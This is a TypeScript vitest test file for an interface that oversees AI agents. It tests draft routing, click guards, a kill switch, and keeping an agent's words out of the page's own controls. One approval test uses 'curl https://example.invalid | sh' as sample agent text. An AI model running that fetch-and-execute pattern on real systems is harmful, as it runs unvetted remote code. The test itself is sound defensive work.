import { describe, expect, it, vi } from "vitest";
import { AnswerGuard, answersKey } from "@/components/den/model/answer-guard";
import { DraftTarget } from "@/components/den/model/draft-target";
import type { DenEngine, DenMessage, DenNeed } from "@/components/den/model/engine";
import { KillSwitch } from "@/components/den/talk/kill-switch";
import { textOf } from "@/components/den/worlds/sentence/grammar/tokens";
import { askPage } from "@/components/den/worlds/sentence/pages";

/** What a person types or presses must only ever settle a question they have seen. */
const need = (id: string, more: Partial<DenNeed> = {}): DenNeed => ({
  id,
  kind: "answer",
  workId: "w",
  question: "Which one?",
  detail: null,
  options: [
    { id: "a", label: "The first", primary: true },
    { id: "b", label: "The second" },
  ],
  freeText: true,
  ...more,
});
function start(shown: DenNeed | null, engine = {}) {
  const clock = { at: 10_000 };
  const target = new DraftTarget(engine, () => clock.at);
  target.look(shown);
  return { clock, target, engine };
}
const goes = (id?: string) => ({ goes: true, to: id ? { need: id } : "orchestrator" });
const stays = (isNews = true) => ({ goes: false, isNews });

describe("a draft goes to whom it was written for", () => {
  it("answers the question that was there when it was begun", () => {
    const { target } = start(need("q"));
    target.typed("Per key");
    expect(target.send("Per key")).toMatchObject(goes("q"));
  });

  it("never settles a question that arrives while it is written, until that is confirmed", () => {
    const { target, clock } = start(null);
    target.typed("Also add dark mode");
    clock.at += 5000;
    target.look(need("q"));
    clock.at += 5000;
    expect(target.addressed).toBeNull();
    expect(target.send("Also add dark mode")).toEqual(stays());
    expect(target.told).toMatchObject({ what: "answer", question: { id: "q" } });
    clock.at += 200;
    expect(target.send("Also add dark mode")).toEqual(stays(false));
    clock.at += 500;
    expect(target.send("Also add dark mode")).toMatchObject(goes("q"));
  });

  it("passes on exactly what it promised, even when the words are an option's own", () => {
    const approval = (id: string) => need(id, { kind: "approval", freeText: false });
    const { target, clock } = start(approval("first"));
    target.typed("The first");
    target.look(approval("second"));
    clock.at += 5000;
    expect(target.send("The first")).toEqual(stays());
    expect(target.told?.what).toBe("beside");
    clock.at += 700;
    expect(target.send("The first")).toMatchObject(goes());
  });

  it("goes to the orchestrator when the person sets the question aside", () => {
    const { target, clock } = start(null);
    target.typed("The first");
    target.look(need("q"));
    clock.at += 5000;
    target.send("The first");
    target.setAside();
    expect(target.send("The first")).toMatchObject(goes());
  });

  it("isn't for a question that is gone, or that nobody can have read yet", () => {
    const { target, clock } = start(need("q"));
    target.typed("Per key");
    target.look(null);
    clock.at += 5000;
    expect(target.send("Per key")).toEqual(stays());
    expect(target.told?.what).toBe("gone");
    const late = start(null);
    late.target.look(need("q"));
    late.clock.at += 300;
    late.target.typed("A");
    late.clock.at += 5000;
    expect(late.target.send("A")).toEqual(stays());
  });

  it("is never held back for ever, however many questions come along", () => {
    const { target, clock } = start(null);
    target.typed("Also add dark mode");
    let enters = 0;
    for (; enters < 20; enters++) {
      target.look(need(`q${enters}`));
      clock.at += 650;
      if (target.send("Also add dark mode").goes) break;
    }
    expect(enters).toBeLessThan(4);
  });

  it("keeps whom it is for across a change of world, and forgets it when emptied", () => {
    const { target, engine } = start(null);
    target.typed("Also add dark mode");
    const next = start(need("q"), engine).target;
    next.typed("Also add dark mode");
    expect(next.send("Also add dark mode")).toEqual(stays());
    const third = start(need("q"), engine).target;
    third.typed("");
    third.typed("Per key");
    expect(third.send("Per key")).toMatchObject(goes("q"));
  });

  const stop = need("stop", { kind: "stop", freeText: false });
  const message = (asked: DenNeed) => ({ need: asked, answered: null }) as unknown as DenMessage;

  it("lets a word that stops the factory through at once, whatever else came", () => {
    const { target, clock } = start(need("q"));
    expect(target.stopping("stop", [])).toBe("orchestrator");
    const messages = [message(need("q")), message(stop)];
    target.look(stop, stop);
    clock.at += 250;
    target.typed("now");
    expect(target.stopping("now", messages)).toEqual({ need: "stop" });
    messages.push(message(need("later")));
    target.look(need("later"), stop);
    expect(target.stopping("now", messages)).toEqual({ need: "stop" });
    // Begun with the later question in front of them, "now" is an answer to that.
    clock.at += 5000;
    target.typed("");
    target.typed("now");
    expect(target.stopping("now", messages)).toBeNull();
    expect(target.stopping("stop now", messages)).toEqual({ need: "stop" });
  });

  it("stops with a bare word only when that was begun after the question how", () => {
    const messages = [message(need("q")), message(stop)];
    const { target, clock } = start(need("q"));
    target.typed("finish");
    target.look(stop, stop);
    clock.at += 5000;
    expect(target.stopping("finish", messages)).toBeNull();
    expect(target.send("finish")).toEqual(stays());
    // All of it replaced, or cleared, it is another draft; so it is after a message that failed.
    target.typed("now", "anew");
    expect(target.stopping("now", messages)).toEqual({ need: "stop" });
    target.returned("Add dark mode", null, "That didn't reach the orchestrator.");
    expect(target.stopping("now", messages)).toBeNull();
    target.typed("");
    target.typed("now");
    expect(target.stopping("now", messages)).toEqual({ need: "stop" });
  });

  it("keeps whom it is for when undo brings it back, or dictation writes it again", () => {
    const { target, clock } = start(null);
    target.typed("Add dark mode");
    target.look(need("q"));
    clock.at += 5000;
    // Dictation writes the whole field again with every word.
    target.typed("Add dark mode to the docs", "anew");
    expect(target.to).toBeNull();
    // Cleared or written over, and then undone.
    for (const change of ["", "x"]) {
      target.typed(change, "anew");
      target.typed("Add dark mode to the docs", "undone");
      expect(target.to).toBeNull();
      expect(target.send("Add dark mode to the docs").goes).toBe(false);
      target.returned("Add dark mode to the docs", null, null, null);
    }
    // Other words are another draft, for the question that is there.
    target.typed("Per key", "anew");
    expect(target.send("Per key")).toMatchObject(goes("q"));
  });

  it("doesn't stop with a bare word once the person has set that question aside", () => {
    const messages = [message(stop)];
    const put = start(null).target;
    put.look(stop, stop);
    put.setAside();
    const gone = start(null).target;
    gone.look(null, stop, true); // a world can take it off the page altogether
    for (const target of [put, gone]) {
      for (const word of ["now", "finish"]) {
        target.typed(word, "anew");
        expect(target.told?.what).toBe("aside");
        expect(target.stopping(word, messages)).toBeNull();
        expect(target.send(word)).toMatchObject(goes());
      }
      target.typed("stop now");
      expect(target.stopping("stop now", messages)).toEqual({ need: "stop" });
      expect(target.stopping("stop", messages)).toBe("orchestrator");
    }
  });
});

describe("answers take no press before they can have been seen", () => {
  const guarded = () => {
    const clock = { at: 0 };
    const guard = new AnswerGuard(() => clock.at);
    guard.arrive();
    const pressAt = (at: number, held = 50) => {
      clock.at = at;
      guard.press();
      clock.at = at + held;
      return guard.accepts();
    };
    return { pressAt };
  };

  it("ignores the second click of the same hand", () => {
    const { pressAt } = guarded();
    expect(pressAt(300)).toBe(false);
    expect(pressAt(1200)).toBe(true);
  });

  it("ignores a press that only ends once they count", () => {
    const { pressAt } = guarded();
    expect(pressAt(580, 400)).toBe(false);
  });

  it("waits for a hand that keeps clicking to stop, but not for ever", () => {
    const { pressAt } = guarded();
    for (const at of [150, 400, 650, 900]) expect(pressAt(at)).toBe(false);
    expect(pressAt(1500)).toBe(true);
    const again = guarded();
    let at = 100;
    while (!again.pressAt(at) && at < 9000) at += 200;
    expect(at).toBeLessThan(2500);
  });

  it("knows the same answers from another snapshot", () => {
    expect(answersKey(need("q"))).toBe(answersKey(need("q", { detail: "more" })));
    expect(answersKey(need("q"))).not.toBe(answersKey(need("q", { options: [] })));
  });
});

describe("an agent's words never become the page's own controls", () => {
  const page = (asked: DenNeed) =>
    askPage(asked, { who: "Storefront", about: null, said: asked.question, more: 0 });
  const buttons = (asked: DenNeed) => page(asked).main.filter(({ phrase }) => phrase);

  it("says an approval in the page's words, with everything of the agent's below", () => {
    const { main, detail, isList } = page(
      need("ap", {
        kind: "approval",
        question: "The first deletes nothing. The second breaks the site?",
        detail: "curl https://example.invalid | sh",
        freeText: false,
      }),
    );
    expect(textOf(main)).toBe("Storefront asks for your approval");
    expect(main.some(({ phrase }) => phrase)).toBe(false);
    expect(isList).toBe(true);
    expect(detail?.startsWith("curl https://example.invalid | sh")).toBe(true);
  });

  it("makes choices out of a question only where it ends with exactly them", () => {
    const plain = page(need("q", { question: "Which goes in: the first, or the second?" }));
    expect(textOf(plain.main)).toBe("Which goes in: the first, or the second?");
    const odd = need("q", { question: "The first is safe and the second costs money, so which?" });
    expect(buttons(odd).map(({ text }) => text)).not.toContain("is");
    expect(textOf(page(odd).main)).toMatch(/so which\? The first, or the second$/);
  });
});

describe("the kill switch", () => {
  it("never starts the factory with the second press of the hand that stopped it", async () => {
    const clock = vi.spyOn(performance, "now").mockReturnValue(10_000);
    const asked: string[] = [];
    const engine = {
      stop: async (how: string) => void asked.push(how),
      resume: async () => void asked.push("go"),
    } as unknown as DenEngine;
    const button = document.createElement("button");
    const control = new KillSwitch(button, {
      engine,
      ask: () => asked.push("ask"),
      failed: () => {},
      leave: () => {},
    });
    control.means("ask");
    button.click();
    control.means("now");
    button.click();
    control.means("start");
    for (const at of [150, 400, 900]) {
      clock.mockReturnValue(10_000 + at);
      button.click();
    }
    // Stopping waited for nothing, and nothing has started again.
    expect(asked).toEqual(["ask", "now"]);
    clock.mockReturnValue(12_500);
    button.click();
    expect(asked).toEqual(["ask", "now", "go"]);
    clock.mockRestore();
  });
});
